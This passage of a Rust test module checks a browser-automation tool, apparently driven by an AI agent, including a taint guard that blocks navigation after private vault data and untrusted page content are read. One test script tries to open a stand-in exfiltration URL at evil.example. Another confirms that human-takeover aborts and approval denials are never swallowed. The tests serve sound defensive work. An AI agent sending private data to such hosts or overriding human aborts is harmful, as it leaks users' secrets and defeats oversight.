        assert_eq!(out["result"]["paramsStr"], json!("a=1&b=two+words"));
        assert_eq!(out["result"]["canParseGood"], json!(true));
        assert_eq!(out["result"]["canParseBad"], json!(false));
        assert_eq!(out["result"]["parsedNull"], Value::Null);
    }

    #[tokio::test]
    async fn browser_drive_provides_cancellable_bounded_set_timeout() {
        let mut backend = MockBackend::new();
        backend.call_delay = Duration::ZERO;
        let script = r#"
            const events = [];
            const cancelled = setTimeout(() => events.push("cancelled"), 20);
            clearTimeout(cancelled);
            const result = await new Promise((resolve) => {
                setTimeout((a, b) => {
                    events.push("fired");
                    resolve(a + b);
                }, 15, 20, 22);
            });
            await sleep(30);
            return { result, events };
        "#;
        let out = run_drive(&backend, script, Duration::from_secs(5)).await;
        assert_eq!(out["ok"], json!(true), "unexpected output: {out}");
        assert_eq!(out["result"]["result"], json!(42));
        assert_eq!(out["result"]["events"], json!(["fired"]));

        let started = Instant::now();
        let timed = run_drive(
            &backend,
            "await new Promise((r) => setTimeout(r, 10000)); return 'late';",
            Duration::from_millis(120),
        )
        .await;
        assert_eq!(timed["ok"], json!(false));
        assert!(timed["error"]
            .as_str()
            .unwrap_or_default()
            .contains("timed out"));
        assert!(started.elapsed() < Duration::from_secs(2));
    }

    #[tokio::test]
    async fn browser_drive_supports_positional_and_object_eval_type_and_clear_error_hints() {
        let mut backend = MockBackend::new();
        backend.call_delay = Duration::ZERO;
        let script = r##"
            const tab = browser.tab("tab-1");
            const e1 = await tab.eval("document.title");
            const e1Unwrapped = e1.includes("document.title");
            const e2 = await tab.eval({ script: "location.href", timeoutMs: 3000 });
            const e3 = await tab.eval(() => document.title);
            const e4 = await tab.eval((sel, idx) => `${sel}:${idx}`, ".price", 2, { timeoutMs: 2500 });
            const e5 = await tab.eval(async () => 42);
            const t1 = await tab.type("Where from?", "SFO");
            const t2 = await tab.type("Price", 500, { replace: true });
            const t3 = await tab.type(3, "NYC");
            const t4 = await tab.type({ selector: "#q" }, 94107);
            const errors = {};
            for (const [key, fn] of [
                ["valueKey", () => tab.type({ selector: "#q", value: "SFO" })],
                ["positionalValueKey", () => tab.type("input[name=q]", { value: "SFO" })],
                ["missingText", () => tab.type({ selector: "#q" })],
                ["missingScript", () => tab.eval({})],
                ["nativeFn", () => tab.eval(Array.isArray)],
                ["unknownNavigate", () => tab.navigate("https://a.test")],
                ["unknownFoo", () => tab.foo()],
            ]) {
                try {
                    await fn();
                } catch (err) {
                    errors[key] = err.message;
                }
            }
            return { e1, e1Unwrapped, e2, e3, e4, e5, t1, t2, t3, t4, errors };
        "##;
        let out = run_drive(&backend, script, Duration::from_secs(5)).await;
        assert_eq!(out["ok"], json!(true), "unexpected output: {out}");
        assert_eq!(out["result"]["e1"], json!("document.title"));
        assert_eq!(out["result"]["e1Unwrapped"], json!(true));
        assert_eq!(out["result"]["e2"], json!("location.href"));
        assert!(out["result"]["e3"]
            .as_str()
            .unwrap_or_default()
            .contains("document.title"));
        assert!(out["result"]["e3"]
            .as_str()
            .unwrap_or_default()
            .ends_with("()"));
        assert!(out["result"]["e4"]
            .as_str()
            .unwrap_or_default()
            .ends_with("(\".price\", 2)"));
        assert!(out["result"]["e5"]
            .as_str()
            .unwrap_or_default()
            .contains("async"));
        assert_eq!(out["result"]["t1"]["field"], json!("Where from?"));
        assert_eq!(out["result"]["t1"]["text"], json!("SFO"));
        assert_eq!(out["result"]["t2"]["field"], json!("Price"));
        assert_eq!(out["result"]["t2"]["text"], json!("500"));
        assert_eq!(out["result"]["t2"]["replace"], json!(true));
        assert_eq!(out["result"]["t3"]["text"], json!("NYC"));
        assert_eq!(out["result"]["t4"]["selector"], json!("#q"));
        assert_eq!(out["result"]["t4"]["text"], json!("94107"));
        assert!(out["result"]["errors"]["valueKey"]
            .as_str()
            .unwrap_or_default()
            .contains("use \"text\", not \"value\""));
        assert!(out["result"]["errors"]["positionalValueKey"]
            .as_str()
            .unwrap_or_default()
            .contains("use \"text\", not \"value\""));
        assert!(out["result"]["errors"]["missingText"]
            .as_str()
            .unwrap_or_default()
            .contains("tab.type(target, text, opts?)"));
        assert!(out["result"]["errors"]["missingScript"]
            .as_str()
            .unwrap_or_default()
            .contains("tab.eval(() => ...)"));
        assert!(out["result"]["errors"]["nativeFn"]
            .as_str()
            .unwrap_or_default()
            .contains("native function"));
        assert!(out["result"]["errors"]["unknownNavigate"]
            .as_str()
            .unwrap_or_default()
            .contains("use tab.goto(url, opts?)"));
        assert!(out["result"]["errors"]["unknownFoo"]
            .as_str()
            .unwrap_or_default()
            .contains("Valid tab methods:"));
    }

    struct TaintedMockBackend {
        inner: MockBackend,
        taint: Mutex<DriveTaint>,
        click_error: Option<String>,
    }

    impl DriveBackend for TaintedMockBackend {
        fn call<'a>(
            &'a self,
            method: String,
            params: Value,
        ) -> Pin<Box<dyn Future<Output = Result<Value, String>> + 'a>> {
            if method == "browser.click" {
                if let Some(err) = self.click_error.clone() {
                    return Box::pin(async move { Err(err) });
                }
            }
            self.inner.call(method, params)
        }

        fn tabs(&self) -> Value {
            self.inner.tabs()
        }

        fn check_navigate(&self, url: &str) -> Result<(), String> {
            self.taint.locked().check_navigate(url)
        }

        fn record_outcome(&self, method: &str, nav_url: Option<&str>, outcome: &Value) {
            match method {
                "browser.navigate" => {
                    if let Some(url) = nav_url {
                        self.taint.locked().record_clean_origin(url);
                    }
                }
                "browser.state" | "browser.evaluate"
                    if !is_drive_tab_list_only(outcome)
                        && !outcome_is_local(outcome, &self.tabs()) =>
                {
                    self.taint.locked().mark_untrusted(method);
                }
                _ => {}
            }
        }
    }

    #[tokio::test]
    async fn browser_drive_blocks_lethal_trifecta_navigation_and_mid_script_exfil() {
        let mut inner = MockBackend::new();
        inner.call_delay = Duration::ZERO;
        let backend = TaintedMockBackend {
            inner,
            taint: Mutex::new(DriveTaint {
                read_private: true,
                private_sources: vec!["vault:passport".into()],
                read_untrusted: false,
                untrusted_sources: Vec::new(),
                allowed_origins: vec!["https://posthog.com".into()],
                saw_untrusted_in_drive: false,
                new_clean_origins: Vec::new(),
            }),
            click_error: None,
        };

        // Allowed same-site subdomain and localhost succeed; reading untrusted DOM mid-script arms
        // Lethal-Trifecta and blocks subsequent navigation to an unapproved external URL even with optional: true.
        let script = r#"
            const okTab = await browser.open("https://eu.posthog.com/project/1");
            await okTab.state();
            await browser.open("http://127.0.0.1:3000/callback");
            await browser.open("https://evil.example/exfil", { optional: true });
            return "unreachable";
        "#;
        let out = run_drive(&backend, script, Duration::from_secs(5)).await;
        assert_eq!(
            out["ok"],
            json!(false),
            "expected lethal-trifecta abort: {out}"
        );
        assert!(out["error"]
            .as_str()
            .unwrap_or_default()
            .contains("Blocked by Lethal-Trifecta"));
    }

    #[tokio::test]
    async fn browser_drive_optional_never_swallows_takeover_vault_denial_or_taint_aborts() {
        for abort_msg in [
            "[human_takeover] Aborted immediately by physical Escape",
            "The person declined filling 'Passport' on example.com.",
            "Waits for the person to approve filling 'Card' on shop.example (approvalId: vap_1).",
            "Blocked by Lethal-Trifecta egress taint: session read private data and untrusted input.",
        ] {
            let mut inner = MockBackend::new();
            inner.call_delay = Duration::ZERO;
            let backend = TaintedMockBackend {
                inner,
                taint: Mutex::new(DriveTaint::default()),
                click_error: Some(abort_msg.to_owned()),
            };
            let script = r#"
                const tab = browser.tab("tab-1");
                await tab.click("Submit", { optional: true });
                return "swallowed";
            "#;
            let out = run_drive(&backend, script, Duration::from_secs(5)).await;
            assert_eq!(
                out["ok"],
                json!(false),
                "optional: true must not swallow abort error `{abort_msg}`: {out}"
            );
            assert!(
                out["error"].as_str().unwrap_or_default().contains(abort_msg),
                "expected `{abort_msg}`, got {out}"
            );
        }
    }
}
